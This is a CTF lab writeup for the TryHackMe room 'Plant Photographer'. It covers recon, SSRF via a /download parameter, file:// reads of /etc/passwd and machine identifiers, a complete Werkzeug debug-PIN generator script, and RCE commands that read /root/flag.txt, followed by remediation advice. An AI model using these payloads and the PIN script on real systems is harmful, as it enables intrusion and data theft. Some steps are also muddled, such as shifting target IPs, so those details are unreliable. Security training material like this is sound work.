
# 🌿 TryHackMe: Plant Photographer – Walkthrough & Writeup

## 📋 Room Information

- **Platform:** TryHackMe
- **Room Name:** Plant Photographer
- **Difficulty:** Hard
- **Category / Domain:** Web Exploitation / SSRF / Remote Code Execution (RCE)
- **Author:** MD.SYFUL HAQUE
- **Tools Used:** `Nmap`, `cURL` / `Burp Suite`, `FFUF` / `Gobuster`, `Python` (Werkzeug Console PIN Generator)


## 📋 Executive Summary

A botanist and photographer has built a website from scratch to showcase a portfolio of images featuring rare plants. Our task is to conduct a security audit of the application, identify backend vulnerabilities, and retrieve the flags hidden within the system.


---

## 🛠️ Methodology & Attack Chain

1. **Reconnaissance & Enumeration:** Discovering hidden endpoints through port scanning and directory brute-forcing.
2. **Error-Based Information Disclosure:** Extracting API keys and file paths from debug errors by sending incorrect parameters to the `/download` endpoint.
3. **SSRF & Arbitrary File Read:** Reading local files by utilizing the `file://` protocol and a URL-encoded fragment (`%23`).
4. **Werkzeug Debug PIN Generation & RCE:** Generating a Werkzeug PIN by collecting system information (MAC address, Machine ID, path) to achieve Remote Code Execution (RCE).

---

## 🔍 1. Reconnaissance & Enumeration

### Port Scanning

First, `nmap` is used to identify the open ports and services on the target machine:

```bash
nmap -sS -sV -sC -vv -T5 10.16.64.80 -oN Scane.txt -A
```

**Findings:**

> 22/tcp open  ssh     syn-ack ttl 62 OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)

> 80/tcp open  http    syn-ack ttl 61 Werkzeug httpd 0.16.0 (Python 3.10.7)



### Directory Enumeration

`gobuster` or `ffuf` are run to discover hidden paths in a web application:

```bash
gobuster dir -u http://10.48.177.46 -w /usr/share/wordlists/SecLists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt -t 50
```
```bash
dirb http://10.48.177.46
```

**Discovered Endpoints:**

* `/admin` — Accessible only from `localhost`.
* `/console` — Werkzeug Interactive Debugger (protected by a PIN).
* `/download` — File download feature.

---

## 💥 2. Error Disclosure & Flag 1

When analyzing parameters at the `/download` endpoint (for instance, by providing invalid input for the `url` or `file` parameters), the application displays a detailed traceback error because Flask's debug mode is enabled.

Start Netcat

```bash
nc -lvnp 1234
```
Parameter

> You can see the parameter go to inspect(Q) of website page and click the downloads options of website page and refresh the inspect(Q) then you will see the parameter

Http Visit

```bash
http://10.48.177.46/download?server=192.168.128.231:1234&id=75482342
```
> When you run this parameter on url you will get access shell in netcat and also saw first flag

**Key Findings from Traceback:**

The source code path and structure of the application are exposed.

An **API Key** for communicating with the internal storage service, as well as **Flag 1**, are discovered.

> **Flag 1:** `THM{**************}`
---

## 🌐 3. SSRF Exploitation & Flag 2

The `/download` endpoint fetches a user-supplied URL from the backend, which creates a **Server-Side Request Forgery (SSRF)** vulnerability. This makes it possible to access the `/admin` page—which is restricted to localhost—through this vulnerability.


When you run this parameter on url a picture will be download and you will get 2nd flag on picture

```bash
http://10.48.177.46/download?server=localhost:8087/admin?&id=123
```

The response contains information about the admin panel as well as **Flag 2**.

> **Flag 2:** `THM{***************}`


---

## 📂 4. Local File Read via `file://` & Fragment Bypass

Arbitrary Local File Read (LFI) is achieved by using a URL-encoded hash/fragment (`%23`) and the `file://` protocol to bypass specific extension or path concatenation in the code:

```bash
curl "http://10.48.177.46/download?url=file:///etc/passwd%23"
```

### Gathering Data for Werkzeug PIN

The system variables required to unlock `/console` are obtained using the same method:

1. **Username:** Obtained from `/etc/passwd` and `/proc/self/environ`.
2. **Module Name:** `flask.app`
3. **App Name:** `Flask`
4. **Flask `app.py` Path:** Obtained from the error traceback (e.g., `/usr/local/lib/python3.10/site-packages/flask/app.py`).
5. **Network Interface & MAC Address:**
* Interface Name: `file:///proc/net/arp%23` (e.g., `eth0`)
* MAC Address: `file:///sys/class/net/eth0/address%23` (converted from Hex to Decimal).
6. **Machine ID:** Obtained from `file:///etc/machine-id%23` and `file:///proc/sys/kernel/random/boot_id%23`.

---

## 🔓 5. Werkzeug Console PIN Bypass & RCE (Flag 3)

In version 0.16.0 of Werkzeug, the **MD5** hashing algorithm is used for PIN generation. The collected data is used to generate the correct PIN via the following Python script:

```python
import hashlib
from itertools import chain

probably_public_bits = [
    '<USERNAME>',  # e.g., jay
    'flask.app',
    'Flask',
    '<PATH_TO_FLASK_APP_PY>'
]

private_bits = [
    '<MAC_ADDRESS_DECIMAL>',  # e.g., str(int('02:42:ac:11:00:02'.replace(':', ''), 16))
    '<MACHINE_ID>'
]

h = hashlib.md5()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode('utf-8')
    h.update(bit)
h.update(b'cookiesalt')

cookie_name = '__wzd' + h.hexdigest()[:20]

num = None
if num is None:
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]

rv = None
if rv is None:
    for group_size in 5, 4, 3:
        if len(num) % group_size == 0:
            rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                          for x in range(0, len(num), group_size))
            break
    else:
        rv = num

print(f"Generated PIN: {rv}")
```

### Achieving Remote Code Execution

1. Navigate to `http://10.48.177.46/console` and enter the generated PIN.
2. Once the interactive Python shell is unlocked, execute OS commands to retrieve the final flag:

When you get pin in console will be ready to use 

```python
>>> import os
>>> print(os.popen('id; ls -la; cat /root/flag.txt').read())
```

> **Flag 3:** `THM{***************}`

---

## 🛡️ Remediation & Security Recommendations

* **Disable Debug Mode in Production:** Never keep Flask’s `debug=True` enabled in a production environment.
* **Input Validation & Allowlisting (SSRF Mitigation):** Block schemes such as `file://`, `gopher://`, etc., in user-provided URLs, and implement an allowlist for permitted domains/IP addresses.
* **Strict Path Sanitization:** When handling file downloads, do not directly append user input to file paths or URLs; instead, use a secure mapping mechanism.
---

